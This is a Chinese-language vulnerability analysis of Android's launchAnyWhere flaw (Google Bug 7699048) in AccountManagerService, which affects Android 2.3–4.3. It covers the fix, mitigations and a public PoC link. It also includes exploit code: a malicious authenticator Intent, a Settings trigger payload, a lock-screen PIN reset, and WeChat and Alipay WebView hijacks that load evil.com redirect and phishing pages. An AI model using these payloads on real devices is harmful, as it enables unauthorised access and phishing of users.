---
title: Android launchAnyWhere漏洞（Google Bug 7699048）利用AccountManagerService绕过Activity组件权限限制
description: 深度解析Android launchAnyWhere漏洞（Google Bug 7699048）原理与利用，该漏洞存在于AccountManagerService中，允许攻击者通过恶意AccountAuthenticator返回任意Intent，经由系统服务在目标进程（如Settings）上下文中启动未导出的Activity，突破组件访问隔离。影响Android
  2.3~4.3，Android 4.4通过签名校验修复。
category: program-analysis
tags:
- Android
- AccountManagerService
- Activity组件权限绕过
- launchAnyWhere
- Google Bug 7699048
- 组件安全
- 权限提升
- 漏洞分析
date: '2014-08-19'
updated: '2026-11-20'
---

## 漏洞概述

**launchAnyWhere**（Google Bug 7699048）是Android系统中一个组件权限绕过漏洞，存在于`AccountManagerService`的账户添加流程中。攻击者可构造恶意`AccountAuthenticator`，在`addAccount`回调中返回指向任意组件的`Intent`，经由`AccountManagerResponse`在调用方进程（如系统设置`Settings`，持有`system`权限）上下文中调用`startActivity`，从而启动目标应用未导出的`Activity`。

- **影响版本**：Android 2.3 ~ 4.3
- **修复版本**：Android 4.4 (KitKat)
- **修复方案**：在`AccountManagerResponse.onResult`中校验返回`Intent`目标组件与认证器`Authenticator`是否具有相同签名，不一致则抛出`SecurityException`。

## 背景知识：AccountManagerService 与 AccountAuthenticator

### AccountManagerService 架构

`AccountManagerService`是系统服务之一，暴露给开发者的接口为`AccountManager`。其核心职责是管理用户的各类网络账号（如Google账号、微信、支付宝等），为应用提供获取账号Token、调用网络服务的能力。

由于不同账号体系的登录方式、Token获取机制存在差异，Android设计了**可插件化的认证机制**：由提供账号的应用实现`AccountAuthenticator`，自行处理登录UI、凭据校验、Token缓存等逻辑。

### 应用接入认证体系的步骤

1. **声明认证服务**  
   在`AndroidManifest.xml`中声明`AuthenticationService`，导出并响应`android.accounts.AccountAuthenticator`动作：

   ```xml
   <service
       android:name=".authenticator.AuthenticationService"
       android:exported="true">
       <intent-filter>
           <action android:name="android.accounts.AccountAuthenticator" />
       </intent-filter>
       <meta-data
           android:name="android.accounts.AccountAuthenticator"
           android:resource="@xml/authenticator" />
   </service>
   ```

2. **提供Binder实现**  
   Service中返回继承自`AbstractAccountAuthenticator`的实现类的`IBinder`：

   ```java
   public IBinder onBind(Intent intent) {
       return mAuthenticator.getIBinder();
   }
   ```

3. **系统设置入口**  
   用户在“设置 → 添加账户”中可见所有注册了认证服务的应用。

> 参考：[[android-shelling-unshelling-techniques]] 中涉及的Android组件机制、[[xiaomi-miui-rce-vulnerability-analysis]] 中的Intent Scheme攻击面分析。

## 漏洞原理深度解析

### 正常添加账户流程

1. **AppA**（调用方，如`Settings`）调用`AccountManager.addAccount`请求添加特定类型账号。
2. **AccountManagerService** 查询到 **AppB**（提供认证器的应用）可服务该账号类型，向AppB的`Authenticator`发起`addAccount`请求。
3. **AppB** 在`addAccount`中构造一个`Intent`（指向自己的登录Activity），封装进`Bundle`并返回（Key为`AccountManager.KEY_INTENT`）。
4. **AccountManagerService** 将该`Bundle`回传给AppA进程中的`AccountManagerResponse`。
5. `AccountManagerResponse.onResult` 中提取`Intent`并调用 `mActivity.startActivity(intent)` 启动登录界面。

### 关键缺陷：Intent 完全可控

`AccountManagerResponse` 运行在 **AppA的进程空间**，且拥有AppA的权限（若AppA为`Settings`则为`system`权限）。而Step 3中返回的`Intent`由**AppB完全构造**，包括：
- `ComponentName`（目标包名、类名）
- `Action`
- `Flags`（如`FLAG_ACTIVITY_NEW_TASK`）
- `Extras`（任意附加数据）

**无任何校验机制**确保该`Intent`指向AppB自有组件，亦无校验AppB签名与目标组件归属一致。因此，恶意AppB可指定任意目标应用的**未导出`Activity`**，由高权限的AppA代为启动。

### 代码还原（Framework层）

**AppB 侧恶意构造**：

```java
public Bundle addAccount(AccountAuthenticatorResponse response, String accountType,
                         String authTokenType, String[] requiredFeatures, Bundle options) {
    Intent intent = new Intent();
    intent.setComponent(new ComponentName(
        "com.target.app",
        "com.target.app.NonExportedActivity"));
    intent.setAction(Intent.ACTION_RUN);
    intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
    // 可携带任意Extra数据
    intent.putExtra("malicious_data", "payload");

    Bundle bundle = new Bundle();
    bundle.putParcelable(AccountManager.KEY_INTENT, intent);
    return bundle;
}
```

**Framework 侧盲目启动**（`AccountManagerResponse.onResult`，Android 4.3及之前）：

```java
public void onResult(Bundle bundle) {
    Intent intent = bundle.getParcelable(KEY_INTENT);
    if (intent != null && mActivity != null) {
        // 直接启动，无签名/归属校验
        mActivity.startActivity(intent);
    }
    // ...
}
```

## 攻击链构造：如何触发 Settings 调用 addAccount

直接等待用户进入“设置 → 添加账户”点击攻击者账号类型，成功率极低。但`Settings`内部已暴露可程序化触发的入口：`com.android.settings.accounts.AddAccountSettings`。

### 触发 Payload

```java
Intent intent1 = new Intent();
intent1.setComponent(new ComponentName(
    "com.android.settings",
    "com.android.settings.accounts.AddAccountSettings"));
intent1.setAction(Intent.ACTION_RUN);
intent1.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

String authTypes[] = { "com.attacker.account.TYPE" }; // 攻击者注册的账号类型
intent1.putExtra("account_types", authTypes);

startActivity(intent1);
```

调用后，`Settings` 会以 `system` UID 向 `AccountManagerService` 发起该账号类型的 `addAccount` 请求，后续流程即进入上述漏洞路径。

> 类似的组件暴露与Intent调用问题可见 [[alipay-activity-hijacking-malware-analysis]]、[[samsung-knox-universalmdmclient-silent-install-vulnerability]]。

## 典型攻击场景与利用示例

### 绕过系统锁屏密码重置界面

直接启动`Settings`内部未导出的`ChooseLockPassword`，重置PIN码：

```java
Intent intent = new Intent();
intent.setComponent(new ComponentName(
    "com.android.settings",
    "com.android.settings.ChooseLockPassword"));
intent.setAction(Intent.ACTION_RUN);
intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
bundle.putParcelable(AccountManager.KEY_INTENT, intent);
```

### 劫启微信内置浏览器加载任意URL

微信`ContactQZoneWebView`未导出，但接受`data`、`baseurl`、`title`等Extra，可加载任意JS代码：

```java
String html = "<script>window.location.href=\"http://evil.com/\";</script>";
Intent intent = new Intent();
intent.setComponent(new ComponentName(
    "com.tencent.mm",
    "com.tencent.mm.plugin.webview.ui.tools.ContactQZoneWebView"));
intent.setAction(Intent.ACTION_RUN);
intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
intent.putExtra("data", html);
intent.putExtra("baseurl", "http://www.g.cn");
intent.putExtra("title", "Account bug");
bundle.putParcelable(AccountManager.KEY_INTENT, intent);
```

### 劫启支付宝钱包内置浏览器

```java
Intent intent = new Intent();
intent.setComponent(new ComponentName(
    "com.eg.android.AlipayGphone",
    "com.alipay.mobile.browser.BrowserActivity")); // 示例类名
intent.setAction(Intent.ACTION_RUN);
intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
intent.putExtra("url", "http://evil.com/phishing.html");
intent.putExtra("title", "Account bug");
bundle.putParcelable(AccountManager.KEY_INTENT, intent);
```

> 组件内WebView加载任意URL结合JS接口漏洞（如`addJavascriptInterface`）可进一步实现RCE，参考 [[xiaomi-miui-rce-vulnerability-analysis]] 中的WebView攻击链。

## 漏洞修复：Android 4.4 引入签名校验

Android 4.4 (KitKat) 在 `AccountManagerResponse.onResult` 中增加签名一致性检查：

```java
@Override
public void onResult(Bundle result) {
    mNumResults++;
    Intent intent = null;
    if (result != null
            && (intent = result.getParcelable(AccountManager.KEY_INTENT)) != null) {
        /*
         * The Authenticator API allows third party authenticators to
         * supply arbitrary intents to other apps that they can run,
         * this can be very bad when those apps are in the system like
         * the System Settings.
         */
        PackageManager pm = mContext.getPackageManager();
        ResolveInfo resolveInfo = pm.resolveActivity(intent, 0);
        int targetUid = resolveInfo.activityInfo.applicationInfo.uid;
        int authenticatorUid = Binder.getCallingUid();

        if (PackageManager.SIGNATURE_MATCH !=
                pm.checkSignatures(authenticatorUid, targetUid)) {
            throw new SecurityException(
                "Activity to be started with KEY_INTENT must "
                + "share Authenticator's signatures");
        }
    }
    if (result != null
            && !TextUtils.isEmpty(result.getString(AccountManager.KEY_AUTHTOKEN))) {
        // ...
    }
}
```

**核心逻辑**：
1. 解析`Intent`目标组件，获取其`applicationInfo.uid`（即目标应用UID）。
2. 获取当前调用者（即`Authenticator`所在进程）的UID：`Binder.getCallingUid()`。
3. 调用`PackageManager.checkSignatures(authenticatorUid, targetUid)`，仅当两者**签名完全一致**（`SIGNATURE_MATCH`）才允许启动。

此修复从根源上阻断了跨应用、跨签名的任意组件启动。

## 缓解与防御建议

| 维度 | 建议 |
|------|------|
| **系统升级** | 升级至 Android 4.4 及以上版本。 |
| **组件最小化导出** | 非必要不导出`Activity`；必须导出时设置`android:permission`或`android:exported="false"`并配合显式`Intent Filter`。 |
| **敏感操作二次确认** | 涉及安全策略变更（如重置锁屏、支付确认）的`Activity`应在`onCreate`中校验调用者身份（`getCallingPackage`/`getCallingUid`）或要求用户交互确认。 |
| **WebView 加固** | 内嵌WebView的`Activity`禁用`addJavascriptInterface`或严格校验加载URL来源，参考 [[android-shelling-unshelling-techniques]] 中的加固方案。 |
| **权限审计** | 定期扫描设备上声明`AccountAuthenticator`的应用，排查恶意/异常认证器。 |

## 相关资源与引用

- **原文来源**：360移动安全博客《launchAnyWhere: Activity组件权限绕过漏洞解析(Google Bug 7699048 )》
- **PoC 代码**：https://github.com/retme7/launchAnyWhere_poc_by_retme_bug_7699048
- **Android 官方修复提交**：https://android.googlesource.com/platform/frameworks/base/+/5bab9da%5E%21/#F0
- **AccountManager 开发指南**：https://developer.android.com/reference/android/accounts/AccountManager.html
- **自定义 Authenticator 教程**：http://udinic.wordpress.com/2013/04/24/write-your-own-android-authenticator/
- **SampleSyncAdapter 示例**：http://androidxref.com/4.3_r2.1/xref/development/samples/SampleSyncAdapter/src/com/example/android/samplesync/authenticator/Authenticator.java

## 交叉引用

- [[android-shelling-unshelling-techniques]] — Android加固与脱壳技术体系，涉及组件保护与动态分析
- [[xiaomi-miui-rce-vulnerability-analysis]] — MIUI浏览器Intent Scheme与WebView RCE攻击链，展示组件调用导致的代码执行
- [[alipay-activity-hijacking-malware-analysis]] — 支付宝木马通过Activity劫持窃取凭证，组件安全视角对比
- [[samsung-knox-universalmdmclient-silent-install-vulnerability]] — 三星KNOX组件权限绕过静默安装漏洞，同类组件隔离失效案例
- [[zipperdown-vulnerability-analysis]] — iOS ZipperDown漏洞，跨平台组件/路径穿越漏洞对比
- [[0w1club-ctf-re-writeup-beginner-challenges]] — 0w1Club CTF题解中包含Android APK逆向与组件分析实战

## 来源

- [360安全应急响应中心-201408-202303_306](../sources/360安全应急响应中心-201408-202303_306.md)
